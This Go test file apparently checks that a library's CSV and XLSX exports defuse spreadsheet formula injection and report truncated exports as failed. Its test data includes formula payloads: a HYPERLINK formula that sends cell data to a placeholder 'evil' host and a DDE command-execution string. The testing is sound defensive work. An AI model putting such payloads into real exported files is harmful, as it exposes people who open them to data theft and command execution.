package e2e

// What an export hands to whoever opens it: cells a spreadsheet would run as
// formulas (audit FILE-6), and a file cut short that looks whole (FILE-11).
//
//	go test ./e2e/ -run TestExportSafety

import (
	"crypto/rand"
	"encoding/csv"
	"encoding/hex"
	"errors"
	"io"
	"net/http"
	"slices"
	"strings"
	"testing"

	"github.com/xaleel/maniflex"
	"github.com/xaleel/maniflex/tests/e2e/testutil"
)

type exportCode string

type exportCellDoc struct {
	maniflex.BaseModel
	Text   string     `json:"text"   db:"text"`
	Code   exportCode `json:"code"   db:"code"`
	Number float64    `json:"number" db:"number"`
}

func exportCellServer(t *testing.T, cfg maniflex.ModelConfig, mw func(*maniflex.Server)) *testutil.Server {
	t.Helper()
	cfg.ExportEnabled = true
	return testutil.NewServer(t, testutil.Options{Models: []any{exportCellDoc{}, cfg}, Middleware: mw})
}

func TestExportSafety_FormulasAreText(t *testing.T) {
	t.Parallel()
	risky := []string{
		`=HYPERLINK("https://evil/?"&A1,"open")`, `=cmd|'/c calc'!A1`, "+1+cmd", "-2+3+cmd", "@SUM(A1)",
		"\t=1", "\r=1", "\n=1", "＝1+1", "＋1+1", "－1+1", "＠SUM(A1)", "+", "-", "--1", "+962 79 123 4567",
	}
	plain := []string{"", "x", "a=b", "'=1", " =1", "-5", "-5.25", "+962791234567", "1-2", "é"}

	for _, raw := range []bool{false, true} {
		srv := exportCellServer(t, maniflex.ModelConfig{ExportRawCSV: raw}, nil)
		want := map[string]string{} // id → cell
		for _, v := range slices.Concat(risky, plain) {
			id := srv.MustID(srv.POST("/export_cell_docs", map[string]any{"text": v, "code": v, "number": -1.5}))
			want[id] = v
			if !raw && slices.Contains(risky, v) {
				want[id] = "'" + v
			}
		}
		resp := srv.GETRaw("/export_cell_docs/export")
		resp.AssertStatus(http.StatusOK)
		rows, err := csv.NewReader(strings.NewReader(string(resp.Body))).ReadAll()
		if err != nil || len(rows) != len(want)+1 {
			t.Fatalf("%d rows, error %v; want %d", len(rows), err, len(want)+1)
		}
		col := func(name string) int { return slices.Index(rows[0], name) }
		for _, row := range rows[1:] {
			// A CSV reader turns \r\n into \n, and nothing else.
			for _, name := range []string{"text", "code"} {
				if got := row[col(name)]; got != want[row[col("id")]] {
					t.Errorf("ExportRawCSV=%v: %s cell %q, want %q", raw, name, got, want[row[col("id")]])
				}
			}
			if got := row[col("number")]; got != "-1.5" {
				t.Errorf("number cell %q, want -1.5", got)
			}
		}
	}
}

// brokenWriter fails once limit bytes have been written.
type brokenWriter struct {
	http.ResponseWriter
	limit int
}

func (w *brokenWriter) Write(p []byte) (int, error) {
	if w.limit -= len(p); w.limit < 0 {
		return 0, errors.New("disk full")
	}
	return w.ResponseWriter.Write(p)
}

func TestExportSafety_AFailedExportIsNotAWholeFile(t *testing.T) {
	t.Parallel()
	for _, format := range []string{"csv", "xlsx"} {
		srv := exportCellServer(t, maniflex.ModelConfig{}, func(s *maniflex.Server) {
			s.Pipeline.Response.Register(func(ctx *maniflex.ServerContext, next func() error) error {
				if ctx.Request.Header.Get("X-Break") != "" {
					ctx.Writer = &brokenWriter{ctx.Writer, 5000}
				}
				return next()
			}, maniflex.ForOperation(maniflex.OpExport))
		})
		for range 40 {
			noise := make([]byte, 400) // random, or an XLSX compresses to less than the limit
			_, _ = rand.Read(noise)
			srv.POST("/export_cell_docs", map[string]any{"text": hex.EncodeToString(noise)}).AssertStatus(http.StatusCreated)
		}
		get := func(header string) error {
			req, _ := http.NewRequest(http.MethodGet, srv.APIPath("/export_cell_docs/export?format="+format), nil)
			req.Header.Set("Accept-Encoding", "identity")
			if header != "" {
				req.Header.Set(header, "1")
			}
			resp, err := http.DefaultClient.Do(req)
			if err != nil {
				return err
			}
			defer resp.Body.Close()
			_, err = io.Copy(io.Discard, resp.Body)
			return err
		}
		if err := get("X-Whole"); err != nil {
			t.Errorf("%s: a good export failed: %v", format, err)
		}
		// More times than there are export slots, each of which must be given back.
		for range maniflex.DefaultMaxConcurrentExports + 1 {
			if err := get("X-Break"); err == nil {
				t.Errorf("%s: an export that failed halfway was received as a complete response", format)
				break
			}
		}
		if err := get("X-Whole"); err != nil {
			t.Errorf("%s: the next export: %v", format, err)
		}
	}
}
